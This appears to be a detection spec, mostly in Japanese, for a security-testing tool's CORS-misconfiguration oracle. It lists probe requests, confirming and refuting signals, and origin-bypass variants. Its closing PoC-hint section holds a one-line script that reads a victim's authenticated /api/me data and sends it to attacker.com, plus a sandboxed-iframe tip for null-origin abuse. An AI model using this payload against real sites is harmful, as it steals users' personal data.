---
type: cors
severity_cap: high
description: CORS misconfiguration の機械的判定基準
---

# CORS Oracle

## 前提データ

```json
{
  "baseline_no_origin": {
    "request": {"method": "GET", "url": "/api/me"},
    "response": {"status": 200, "headers": {}, "body": "{\"email\":\"me@example.com\"}"}
  },
  "attacker_origin_probe": {
    "request": {"method": "GET", "url": "/api/me", "headers": {"Origin": "https://attacker.com"}},
    "response": {
      "status": 200,
      "headers": {
        "Access-Control-Allow-Origin": "https://attacker.com",
        "Access-Control-Allow-Credentials": "true"
      },
      "body": "{\"email\":\"me@example.com\"}"
    }
  },
  "null_origin_probe": {
    "request": {"method": "GET", "url": "/api/me", "headers": {"Origin": "null"}},
    "response": {
      "headers": {"Access-Control-Allow-Origin": "null", "Access-Control-Allow-Credentials": "true"}
    }
  },
  "subdomain_bypass_probe": {
    "request": {"method": "GET", "url": "/api/me", "headers": {"Origin": "https://attacker-example.com"}},
    "response": {"headers": {"Access-Control-Allow-Origin": "https://attacker-example.com"}}
  }
}
```

## required_signals (全て true で confirmed)

### signal-a: acao_reflects_attacker_origin
- **evaluator**: `header_grep`
- **criterion**: `Access-Control-Allow-Origin == <attacker Origin>` で reflect されている
  - OR `Access-Control-Allow-Origin: *` で cookie-authenticated なレスポンスが返る
- **false_positive_guards**:
  - baseline_no_origin では ACAO ヘッダが存在しないか空
  - Origin を 3 種 (`https://attacker.com`, `https://x.attacker.com`, `null`) で試し、全てで reflect されること

### signal-b: credentials_allowed
- **evaluator**: `header_grep`
- **criterion**: `Access-Control-Allow-Credentials: true`
- **false_positive_guards**:
  - AC-Allow-Origin が `*` ではなく具体的な Origin を reflect していること (仕様上 `*` + credentials は browser が拒否)
  - cookie based session でレスポンスに PII が含まれる (認証済みコンテキスト)

### signal-c: response_contains_sensitive_data
- **evaluator**: `body_grep`
- **criterion**: response.body に認証情報由来のフィールド (email, id, api_key, balance, owner, membership 等)
- **false_positive_guards**: baseline (認証なし) では同じデータが返らないこと

## refutation_signals

### signal-r1: no_acao_for_attacker_origin
- **evaluator**: `header_grep`
- **criterion**: `Access-Control-Allow-Origin` が attacker origin を reflect せず、allowlist ドメインのみが通る

### signal-r2: credentials_false_or_missing
- **evaluator**: `header_grep`
- **criterion**: `Access-Control-Allow-Credentials` が存在しないか `false`

### signal-r3: sensitive_data_only_unauth
- **evaluator**: `json_path`
- **criterion**: response.body に PII なし (public endpoint)

## inconclusive_signals

### signal-i1: subdomain_regex_weakness
- **criterion**: `*.example.com` を期待する regex が `attacker-example.com` にもマッチしている可能性
- **推奨 refine**: `attackerexample.com`, `example.com.attacker.com`, `example.com@attacker.com` 等

### signal-i2: null_origin_privileged
- **criterion**: `null` origin が reflect されている (sandboxed iframe, data: URI からアクセス可能)
- **推奨 refine**: `<iframe sandbox src="data:text/html,...">` で exploit 作成

### signal-i3: preflight_only_succeeds
- **criterion**: OPTIONS preflight は通るが actual request で 403
- **推奨 refine**: complex method (PUT, DELETE) で試行

## PoC 生成ヒント

- HTML file としての PoC (`<script>fetch('https://target.com/api/me', {credentials:'include'}).then(r=>r.text()).then(t=>fetch('//attacker.com/?='+btoa(t)))</script>`)
- 被害者が attacker.com にアクセスしたときに target.com のデータが exfiltrate される流れを説明
- Origin header と ACAO reflection の curl 出力
